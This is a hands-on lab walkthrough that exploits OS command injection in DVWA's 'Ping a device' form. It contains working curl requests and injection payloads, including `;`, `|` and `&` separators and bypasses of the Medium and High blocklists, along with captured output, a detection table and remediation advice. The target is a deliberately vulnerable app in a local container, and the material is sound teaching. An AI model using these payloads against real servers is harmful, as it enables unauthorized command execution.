# Lab: DVWA Command Injection

Turn DVWA's "Ping a device" form into an arbitrary shell on the web server, then work out why the injected commands run *after* the ping finishes rather than instead of it.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Injection · **Target:** DVWA v1.10 (`vulnerables/web-dvwa`) · **Difficulty:** Beginner · **Time:** ~45 min · **OWASP:** A03:2021

## Objective

Get command execution as the web server user through a form that was only ever meant to run `ping`.
You will establish that the `ip` parameter is concatenated into a shell command line, append your
own commands with a metacharacter, read back the output of `id` and `uname -a` in the HTTP
response, and finish able to state — with evidence — which OS user you are, which kernel you are on,
and that the host is a container. You will then defeat the Medium and High blocklists, and reason
through what converting this into an interactive shell would require.

## Prerequisites

Knowledge:

- Shell control operators — `;`, `&`, `&&`, `|`, `||`, newline — and what each does to command
  sequencing. This lab is really a lab about that table.
- The idea of a *sink*: a function that hands a string to an interpreter. See
  [[OS-Command-Injection]].

Tooling:

- Docker and `curl`. Nothing else is required.
- **Not required:** Burp Suite, which was not installed on the host that produced this transcript.
  A proxy makes the token-scraping loop more comfortable — see [[Burp-Repeater]] — but `curl` does
  the whole lab.

## Environment Setup

Check the port first. On the host that produced this transcript **port 8080 was already occupied**,
so DVWA was bound to **8081**:

```bash
ss -tlnp | grep -E ':(8080|8081)\b' || echo 'both free'
```

```bash
docker run -d --name dvwa -p 127.0.0.1:8081:80 vulnerables/web-dvwa
```

Browse to `http://127.0.0.1:8081/setup.php` and click **Create / Reset Database**. Log in at
`/login.php` as `admin` / `password` and set **DVWA Security** to **Low** on `/security.php`.

This page submits by **POST**, so unlike the SQL injection lab you need a session cookie *and* the
form's `user_token` on the exploitation request itself:

```bash
cd /tmp && rm -f dvwa.jar

TOKEN=$(curl -s -c dvwa.jar http://127.0.0.1:8081/login.php \
  | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" \
  http://127.0.0.1:8081/login.php

STOKEN=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/security.php \
  | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "security=low&seclev_submit=Submit&user_token=${STOKEN}" \
  http://127.0.0.1:8081/security.php
```

Verify the page is reachable and authenticated before attacking:

```bash
curl -s -b dvwa.jar http://127.0.0.1:8081/vulnerabilities/exec/ \
  | grep -c 'Ping a device'
```

A `1` means you are in. A `0` means you were redirected to the login page — fix that first.

## Walkthrough

### 1. Read the sink

DVWA ships its own source, so start there rather than guessing. The **Low** implementation:

```php
if( isset( $_POST[ 'Submit' ]  ) ) {
	// Get input
	$target = $_REQUEST[ 'ip' ];

	// Determine OS and execute the ping command.
	if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
		// Windows
		$cmd = shell_exec( 'ping  ' . $target );
	}
	else {
		// *nix
		$cmd = shell_exec( 'ping  -c 4 ' . $target );
	}

	// Feedback for the end user
	$html .= "<pre>{$cmd}</pre>";
}
```

Three facts matter. `$target` comes from `$_REQUEST`, so it can arrive by GET *or* POST regardless
of what the form does. It is concatenated onto a command string with no quoting or validation. And
the result goes to `shell_exec()`, which does not execute a program — it hands the whole string to
`/bin/sh`. That last point is the vulnerability: a shell parses metacharacters, and you control
text that reaches the parser.

### 2. Establish the baseline

Send a legitimate address so you know what success looks like before you change anything:

```bash
TOKEN=$(curl -s -b /tmp/dvwa.jar -c /tmp/dvwa.jar \
  http://127.0.0.1:8081/vulnerabilities/exec/ \
  | grep -oP "name='user_token' value='\K[0-9a-f]{32}")

curl -s -b /tmp/dvwa.jar -c /tmp/dvwa.jar \
  --data-urlencode "ip=127.0.0.1" \
  --data-urlencode "Submit=Submit" \
  --data-urlencode "user_token=${TOKEN}" \
  http://127.0.0.1:8081/vulnerabilities/exec/
```

Four ping replies come back inside a `<pre>` block. The application is echoing the raw stdout of a
shell command into the page — which is exactly why this bug is so productive: the output channel is
already built for you.

> [!note] Scrape the token on every request
> `generateSessionToken()` destroys and regenerates `$_SESSION['session_token']` each time a page
> that calls it is rendered. Re-scrape from the response you just received rather than reusing an
> old value, or the next POST is rejected.

### 3. Append a second command

The shell treats `;` as a sequencing operator: run the command to the left, then run the command to
the right. Supply `127.0.0.1; id; uname -a` and the constructed command line becomes:

```bash
ping  -c 4 127.0.0.1; id; uname -a
```

```bash
TOKEN=$(curl -s -b /tmp/dvwa.jar -c /tmp/dvwa.jar \
  http://127.0.0.1:8081/vulnerabilities/exec/ \
  | grep -oP "name='user_token' value='\K[0-9a-f]{32}")

curl -s -b /tmp/dvwa.jar -c /tmp/dvwa.jar \
  --data-urlencode "ip=127.0.0.1; id; uname -a" \
  --data-urlencode "Submit=Submit" \
  --data-urlencode "user_token=${TOKEN}" \
  http://127.0.0.1:8081/vulnerabilities/exec/
```

```http
POST /vulnerabilities/exec/ HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=low
Content-Type: application/x-www-form-urlencoded

ip=127.0.0.1%3B%20id%3B%20uname%20-a&Submit=Submit&user_token=<scraped token>
```

The captured output, verbatim:

```text
4 packets transmitted, 4 packets received, 0% packet loss
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux a6301f3d35d5 6.19.14+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 6.19.14-1+kali1 x86_64 GNU/Linux
```

### 4. Understand the separator behaviour

This is the detail worth internalising, and it is visible in the output above: **the ping summary
appears first, and the injected commands run afterwards.** `;` *appends* a command; it does not
replace the original one. The shell executed all three sequentially and concatenated their stdout
into the single string that `shell_exec()` returned.

Three practical consequences:

- **Latency is a tell, not a failure.** The response takes as long as the ping does before your
  output appears. Testers who time out too early conclude the payload failed.
- **Your output is at the bottom**, buried under the legitimate output. Grep for it.
- **Operators differ, and the difference is exploitable.** `;` always runs the second command. `&&`
  runs it only if the first *succeeded*; `||` only if it *failed* — which is how you get execution
  when the address is unroutable. `|` pipes stdout into the second command, so your output appears
  **alone**, the cleanest option when the legitimate output is noisy. A newline (`%0a`) also
  terminates a command and is frequently missed by filters that only consider punctuation.

### 5. Read what you were given

Three lines of output, three findings:

- `uid=33(www-data) gid=33(www-data) groups=33(www-data)` — the Apache worker user, uid 33 on
  Debian-family systems. Not root. You can read anything world-readable and write wherever
  `www-data` can, which typically includes the web root — the pivot to a persistent web shell. You
  cannot read `/etc/shadow`. Everything from here is a privilege-escalation problem.
- `a6301f3d35d5` — a twelve-hex-character hostname is the classic shape of a Docker container ID.
  You are in a container: bounded blast radius, ephemeral filesystem.
- `6.19.14+kali-amd64 … Kali 6.19.14-1+kali1` — the kernel belongs to the **host**, not the image,
  because containers share the host kernel. This is a fact about the machine running Docker.

> [!note] Do not turn a kernel string into a CVE claim
> Reading a kernel version does not establish that a kernel exploit applies. Version strings from
> distribution kernels are backport-patched and do not map cleanly onto upstream version ranges.
> Verify any candidate against the NVD record and the distribution's own security tracker before
> asserting it in a report — and never state a CVSS score you have not read.

### 6. From single commands to an interactive shell — conceptually

Every request so far has been echoed: you send a command, you get its stdout back, the process
exits. An interactive shell removes that round trip. The mechanism is worth reasoning through
rather than copy-pasting:

1. **You need an outbound path.** The injected process makes a TCP connection *out* to a listener
   you control, because inbound connections to the container are blocked by the fact that you only
   published port 80. This is why reverse shells dominate over bind shells.
2. **You need an interpreter that is present.** The payload is whichever of `bash`, `nc`, `python3`,
   `perl` or `php` actually exists in the image — enumerate with `which`/`command -v` through the
   injection point before committing to one.
3. **You need the connection to outlive the request.** PHP's `max_execution_time` and the web
   server's request timeout will reap a foreground child; backgrounding or `setsid` is what makes
   the session persist after the HTTP response is returned.
4. **You are still `www-data`.** A shell is a better interface to the same privileges, not more.

The vault covers the payload catalogue and listener setup in
[[Command-Injection-Payload]] and the escalation that follows in
[[Blind-OS-Command-Injection-Example]]. In this lab, keep any listener on `127.0.0.1` — the whole
point of binding the container to loopback is that nothing here should touch a network you share.

### 7. Defeat the Medium blocklist

Set **DVWA Security** to **Medium**. The source adds a filter:

```php
	// Set blacklist
	$substitutions = array(
		'&&' => '',
		';'  => '',
	);

	// Remove any of the charactars in the array (blacklist).
	$target = str_replace( array_keys( $substitutions ), $substitutions, $target );
```

Exactly two strings are removed: `&&` and `;`. The author enumerated the separators they happened
to think of. `|`, `||`, `&`, and a raw newline all survive untouched:

```text
127.0.0.1 | id
127.0.0.1 & id
```

Note also that stripping is a **single pass**: a filter that removes `&&` from `&&&&` leaves `&&`
behind — the classic strip-once-then-reassemble bug. This is the general failure of blocklists.
They enumerate badness, and the shell's grammar is larger than any list written from memory.

### 8. Defeat the High blocklist

High extends the list considerably:

```php
	// Set blacklist
	$substitutions = array(
		'&'  => '',
		';'  => '',
		'| ' => '',
		'-'  => '',
		'$'  => '',
		'('  => '',
		')'  => '',
		'`'  => '',
		'||' => '',
	);
```

Read that list character by character and one entry is wrong. The pipe is blocked as `'| '` — a
pipe **followed by a space**. A pipe with no trailing space is not in the list:

```text
127.0.0.1|id
```

That single missing space is the entire High-level bypass, and it is a perfect illustration of why
blocklists fail in review as well as in production: the flaw is invisible unless you read the
literal, including its whitespace. Note as well that `-` is stripped from *user* input while the
hard-coded `-c 4` is unaffected, because the filter runs before concatenation.

## Expected Result

> [!success] Proof of exploitation
> The response body contains three distinct outputs from a form that is only supposed to ping: the
> ping summary `4 packets transmitted, 4 packets received, 0% packet loss`, followed by
> `uid=33(www-data) gid=33(www-data) groups=33(www-data)`, followed by
> `Linux a6301f3d35d5 6.19.14+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 6.19.14-1+kali1 x86_64 GNU/Linux`.
> The ordering is itself the proof: the injected commands ran *after* the legitimate one, confirming
> that `;` appended to the command line rather than replacing it.

## Detection

| Source | Signal |
| --- | --- |
| Web server access log | Little to nothing — the most important line in this table. The payload travels in a **POST body**, which access logs do not record: you get `POST /vulnerabilities/exec/ 200` and no indication of what ran. |
| Process accounting / auditd / EDR | The decisive signal. `apache2` spawning `/bin/sh`, and `sh` spawning `id`, `uname`, `curl` or `python3`, is a process tree with no legitimate cause on a web server. Alert on the parent-child relationship, not the argument strings. |
| Egress netflow / firewall logs | Outbound TCP initiated by the web server process to an unexpected destination and port — the signature of the reverse shell in step 6. Egress filtering both detects and prevents. |
| Response size | A large deviation in body size for a fixed-shape endpoint is a cheap payload-agnostic heuristic. |

The lesson mirrors the one for testers: this vulnerability is nearly invisible at the HTTP layer and
extremely loud at the process layer. Instrument accordingly.

## Remediation

Do not filter metacharacters. Remove the shell.

The correct fix is to stop building a command line at all: use an API that takes an argument
**vector**, so the OS passes arguments directly to the target program and no shell ever parses
them. In PHP that means `proc_open()` or `pcntl_exec()` with an array of arguments; in Python,
`subprocess.run([...])` **without** `shell=True`; in Java, `ProcessBuilder` with separate
arguments. With an argument vector, `127.0.0.1; id` is simply an invalid hostname passed to `ping`.

Better still, do not shell out — a socket connect or an ICMP library call tests reachability with
no external process at all.

Where a command genuinely must be run, validate the input against a strict allow-list of shape.
DVWA's own `impossible.php` does exactly that:

```php
	// Split the IP into 4 octects
	$octet = explode( ".", $target );

	// Check IF each octet is an integer
	if( ( is_numeric( $octet[0] ) ) && ( is_numeric( $octet[1] ) ) && ( is_numeric( $octet[2] ) ) && ( is_numeric( $octet[3] ) ) && ( sizeof( $octet ) == 4 ) ) {
		// If all 4 octets are int's put the IP back together.
		$target = $octet[0] . '.' . $octet[1] . '.' . $octet[2] . '.' . $octet[3];
```

The critical move is the last line: the value is **reconstructed from validated components** rather
than the original string being passed through after a check. Nothing of the attacker's text
survives into the command.

In priority order:

1. **Eliminate the shell** — argument vectors, or a native library instead of an external binary.
2. **Allow-list and reconstruct** the input if a command line is unavoidable.
3. **Run the web process with minimal privileges**, unable to write to the web root, so command
   execution does not become a persistent web shell.
4. **Egress-filter the application tier** so a reverse shell has nowhere to connect.
5. **Monitor process ancestry**, so that if all of the above fails, it is noisy.

## Cleanup

```bash
docker rm -f dvwa
rm -f /tmp/dvwa.jar
```

If you experimented with a listener, stop it and confirm nothing is still bound:

```bash
ss -tlnp | grep -E ':(4444|9001)\b' || echo 'no listeners'
```

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `docker: Bind for 127.0.0.1:8080 failed: port is already allocated` | Another service holds 8080 | Bind 8081 as shown; run the `ss -tlnp` check first |
| `CSRF token is incorrect` and a redirect | Reused a stale `user_token` | Re-scrape the token from the most recent response; it is regenerated on every render |
| Only ping output, no injected output | Security level is not Low, or the metacharacter was stripped by your shell before `curl` saw it | Confirm `security=low`; always pass the payload via `--data-urlencode` in single quotes |
| Response hangs for several seconds | Expected — `ping -c 4` runs to completion first | Wait; do not lower `curl`'s timeout below ~10 s |
| Nothing works at Medium with `;`, or `uname -a` fails at High | `;` is removed at Medium; `-` is stripped at High | Use `\|`, `\|\|`, `&` or a newline at Medium; a dash-free payload such as `127.0.0.1\|id` at High |

## References

- [DVWA — digininja/DVWA](https://github.com/digininja/DVWA) — upstream project and the per-level source quoted above.
- [OWASP OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html) — the argument-vector-first hierarchy used in remediation.
- [OWASP Web Security Testing Guide — Testing for Command Injection](https://owasp.org/www-project-web-security-testing-guide/) — the methodology this walkthrough follows.
- [CWE-78: Improper Neutralization of Special Elements used in an OS Command](https://cwe.mitre.org/data/definitions/78.html) — the weakness class.
- [PHP Manual — shell_exec()](https://www.php.net/manual/en/function.shell-exec.php) and [proc_open()](https://www.php.net/manual/en/function.proc-open.php) — the vulnerable sink, and the argument-array API that replaces it.

## Related

- [[OS-Command-Injection]] — the technique note this lab puts into practice.
- [[Blind-OS-Command-Injection-Example]] — what to do when the output is not echoed back to you.
- [[Command-Injection-Payload]] — the separator and payload catalogue behind steps 4, 7 and 8.
- [[Code-Injection]] — the neighbouring class where input reaches a language interpreter instead of a shell.
- [[PHP-Sink-Taxonomy]] — the full list of PHP functions that behave like `shell_exec()`, for review work.
- [[Lab-DVWA-SQL-Injection]] — the same concatenation mistake against a different interpreter.
- [[Lab-DVWA-File-Inclusion]] — the other DVWA path that ends in code execution as `www-data`.
